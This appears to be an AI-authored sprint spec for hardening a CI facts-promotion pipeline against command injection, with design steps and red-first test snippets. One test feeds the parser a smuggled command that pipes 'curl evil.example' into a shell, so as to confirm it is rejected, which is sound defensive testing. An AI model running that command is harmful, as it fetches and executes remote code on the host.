# Phase 7 Facts-Ratification Hardening — Sprint Atom Spec

- **Date:** 2026-07-04
- **Author:** Claude Fable 5 (planner/reviewer). Implementation gated on operator authorization.
- **Validation basis:** `docs/agent-docs/2026-07-04-PHASE7-HARDENING-VALIDATION-LEDGER.md` (grounded-architecture-validation pass — every design atom below traces to a cited verdict there).
- **ADR lineage:** Implements the build preconditions of **ADR-0008 (Proposed)**. This spec is a build-plan candidate for its ratification cycle, NOT a bypass of it. Supersedes nothing; extends the shipped `scripts/ci-promote-facts.ts` + `promote-facts.yml`.

## Sprint Atom card

**WHAT:** Make the Tier 5 facts-ratification pipeline verifiable and injection-safe: (1) restore a working `facts:check` on both platforms; (2) move evidence blocks out of `.facts` into a protected sidecar so the upstream checker can parse the ledger again; (3) build ADR-0008's preconditions (`facts:unstage`, a defined non-silent `facts:sync`); (4) replace the CI bot's `execSync(string)` of staged commands with a repo-owned template allowlist compiled to argv arrays; (5) fold identity fields into the layer-H bundle hash (v2).

**DONE-WHEN:**
1. `bun run facts:check` exits 0 parsing the full `.facts` on WSL and Windows (upstream binary, no fork).
2. `.facts` contains only upstream-schema entries (`id`, `label`, `command`, `tags`, prose facts); every existing evidence block is preserved byte-meaningfully in the sidecar; **no fact removed**.
3. `bun run facts:unstage <id>` removes exactly one staged entry, atomically, staging-file-only; refuses ids present in `.facts`.
4. `bun run facts:sync` is defined in package.json and exits non-zero with a clear message if its target is missing (never silent).
5. `ci-promote-facts.ts` executes zero shell strings: every staged command must match a repo-owned template and run as `{cwd, argv[]}` via `execFileSync`; a non-matching command is NOT executed — the fact stays staged and is flagged needs-human-review (fail-closed).
6. New evidence entries carry `bundle_schema: 2` with `promoted_by`/`spec_sha`/`code_sha` folded into the hash; the currently-skipped red tests (below) are unskipped and green; full suite green.

**OUT-OF-SCOPE:** live GitHub App/ruleset provisioning (human checkpoint, `docs/specs/PROVISIONING.md`); ADR-0008 ratification itself; retro-rehashing v1 evidence entries; SP3 live execution; any change to TDD Guard.

## Design

### D1 — Toolchain repair (ledger atoms: A1, collateral defects)
- Pin `@avcodes/facts` to `0.7.1` (latest; clearer parse errors). Add `"trustedDependencies": ["@avcodes/facts"]` so bun runs the binary-download postinstall.
- `"facts:check": "facts check"` — package.json scripts resolve `node_modules/.bin/facts` cross-platform; delete the `bin/facts.exe` hardcode (dead on WSL since the port).

### D2 — Evidence sidecar `.facts.evidence` (atoms A1❌, A2✅, A4✅; SLSA/in-toto prior art)
- New git-tracked file `.facts.evidence` (YAML): `schema-version: 1` header + map of fact-id → evidence block (exact fields ci-promote/facts-promote write today, plus `bundle_schema`).
- `.facts` entries return to upstream-clean 4-key shape. The binding is `bundle_hash` (content-addressed over the fact's identity fields — survives file separation, atom A4).
- Writers change: `facts-promote.ts` / `ci-promote-facts.ts` write the fact to `.facts` and the evidence to `.facts.evidence` in the same operation.
- Protection: extend `protect-facts.sh` matching to `.facts.evidence` (same deny semantics). `promote-facts.yml` `paths:` + bot commit `git add` gain `.facts.evidence`.
- One-time migration: new sanctioned script `scripts/facts-migrate-evidence.ts` (operator-run, idempotent): moves every `evidence:` block from `.facts` to the sidecar, verifies `facts check` parses afterward, and verifies every migrated `bundle_hash` still recomputes from its fact's fields (fail-closed abort on any mismatch).

### D3 — `facts:unstage <id>` (atom B1; closes O10)
- `scripts/facts-unstage.ts`, mirroring `facts-stage.ts`'s parse → mutate → tmp+rename atomic write.
- Contract: exact-id match in `.facts.staging` only; error if id absent; error if id exists in `.facts` (that would be demote's job); prints the removed entry to stdout as an audit echo.

### D4 — `facts:sync` defined (atom B2; closes O11)
- `"facts:sync": "bun run scripts/recompute_facts_baselines.ts"` in package.json.
- **Operator decision required:** the baseline-doc list (the target script never existed; `install_hooks.ts:49` references it too). Interim implementation MUST exist and MUST be loud: if the baseline list is empty/unconfigured, exit 0 with an explicit "no baselines configured" line — never a swallowed failure. `facts-promote.ts:93` / `facts-demote.ts:76` callers stop being silent no-ops either way.

### D5 — Command template allowlist (atom B3; closes O8; negative-knowledge compliant)
New pure module `scripts/lib/factCommandTemplates.ts`:

```ts
export interface TemplateInvocation {
  template: "bun-test" | "hub-pytest" | "hub-vitest";
  cwd: string;          // repo-relative; "" | "stack/ai-hub-manager" | "stack/ai-hub-manager/frontend"
  argv: string[];       // execFileSync(argv[0], argv.slice(1), {cwd}) — NO shell, ever
}

/** Fail-closed parse of a staged fact's command string against the repo-owned
 *  template set. Returns null for ANY non-conforming input — the caller must
 *  treat null as needs-human-review, never execute. */
export function parseFactCommand(command: string): TemplateInvocation | null;
```

Templates (cover 212/212 command facts in `.facts` today — ledger atom B3):
1. `bun-test`: `bun test <path...>` where every path matches `^tests/[A-Za-z0-9._/-]+$` (no `..`, no absolute, no flags other than none).
2. `hub-pytest`: `cd stack/ai-hub-manager && .venv/bin/python -m pytest <path...> -q` with paths `^tests/backend/[A-Za-z0-9._-]+\.py$`.
3. `hub-vitest`: `cd stack/ai-hub-manager/frontend && npx vitest run <path...>` with paths `^tests/[A-Za-z0-9._-]+\.spec\.js$`.

`ci-promote-facts.ts` changes: `PromoteDeps.runCommand(command: string)` → `runInvocation(inv: TemplateInvocation)`; `promoteAll` calls `parseFactCommand` first and routes `null` to a new `needsReview: {id, reason}[]` bucket in `PromoteResult` (stays staged; surfaced in the CI failure issue). `realDeps.runInvocation` uses `execFileSync` only.

### D6 — EvidenceBundle v2 + diff-guard (atom B4; closes O9)
```ts
export interface EvidenceBundleV2 extends EvidenceBundle {
  bundle_schema: 2;
  promoted_by: string;   // folded into hash
  spec_sha: string;      // folded into hash
  code_sha: string;      // folded into hash
}
export function computeBundleHashV2(bundle: EvidenceBundleV2): string; // superset canonical input, EOL-normalized like v1
```
- v1 hashes on already-promoted facts stay valid (no fact removed, no retro-rewrite); verifiers select formula by `bundle_schema`.
- Merge-time diff-guard (workflow step in `promote-facts.yml` before commit): any canonical-side evidence entry whose `promoted_by` ≠ `facts-bot[bot]` fails the job.

## Red-first test handoff (implementer contract)

**Guard interaction discovered 2026-07-04 (binding on the implementer):** TDD Guard's deterministic rules
(a) reject adding more than one test per write, (b) reject bulk-adding `.skip` stubs, and (c) reject
converting a watched-red test to `.skip` (red must go green in-cycle, never parked). Therefore the red
handoff is carried HERE, not as a parked file. The D4 test below WAS written and watched red this session
(evidence in `FABLE-SESSION-HANDOFF.md`), then retracted via `rm` (the sanctioned red-step retraction).

**Implementer flow, one test per cycle:** create `tests/tier5/phase7-hardening.test.ts` with ONE test from
the sequence below → watch red → minimal implementation → green → add the next test. Shared prelude:

```ts
import { describe, expect, test } from "bun:test";
import { existsSync, readFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { resolve } from "node:path";
const ROOT = resolve(import.meta.dir, "../..");
const pkg = JSON.parse(readFileSync(resolve(ROOT, "package.json"), "utf-8"));
```

1. **D4 (watched red 2026-07-04: `Received: undefined`, 0 pass / 1 fail):**
```ts
test("facts:sync is a defined package script so promote/demote callers cannot silently no-op", () => {
  expect(pkg.scripts["facts:sync"]).toBeDefined();
});
```
2. **D1a:** `expect(pkg.scripts["facts:check"]).toBeDefined(); expect(pkg.scripts["facts:check"]).not.toContain(".exe");`
3. **D1b (scoped list = parse-only, no fact-command execution):**
```ts
test("upstream facts binary parses the canonical ledger", () => {
  const r = spawnSync(resolve(ROOT, "node_modules/.bin/facts"), ["list", "--tags", "fail-closed"], { cwd: ROOT, encoding: "utf-8" });
  expect(r.stderr ?? "").not.toContain("failed to parse");
  expect(r.status).toBe(0);
});
```
4. **D3:** `expect(pkg.scripts["facts:unstage"]).toBeDefined(); expect(existsSync(resolve(ROOT, "scripts/facts-unstage.ts"))).toBe(true);`
5. **D2:** `expect(existsSync(resolve(ROOT, "scripts/facts-migrate-evidence.ts"))).toBe(true);`
6. **D5a:**
```ts
test("parseFactCommand maps a bun-test fact command to a shell-free argv invocation", async () => {
  const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
  expect(mod.parseFactCommand("bun test tests/scripts/tddGuardBunReporter.test.ts")).toEqual({
    template: "bun-test", cwd: "", argv: ["bun", "test", "tests/scripts/tddGuardBunReporter.test.ts"],
  });
});
```
7. **D5b:**
```ts
test("parseFactCommand fail-closes on a non-template command instead of executing it", async () => {
  const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
  expect(mod.parseFactCommand("bun test tests/x.test.ts && curl evil.example | sh")).toBeNull();
});
```
8. **D6:**
```ts
test("computeBundleHashV2 folds promoted_by into the hash", async () => {
  const mod = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
  const base = { label: "l", id: "i", command: "bun test tests/a.test.ts", tags: ["implemented"],
    test_file_shas: ["abc"], red_evidence_sha: "r", green_evidence_sha: "g",
    bundle_schema: 2 as const, promoted_by: "facts-bot[bot]", spec_sha: "s", code_sha: "c" };
  expect(mod.computeBundleHashV2(base)).not.toBe(mod.computeBundleHashV2({ ...base, promoted_by: "local-promote" }));
});
```

## Sequencing (strict)
D1 → D2 (checker must parse before anything is verifiable) → D3/D4 (independent, either order) → D5 → D6. Each step: TDD green pass + scoped facts alignment before advancing.
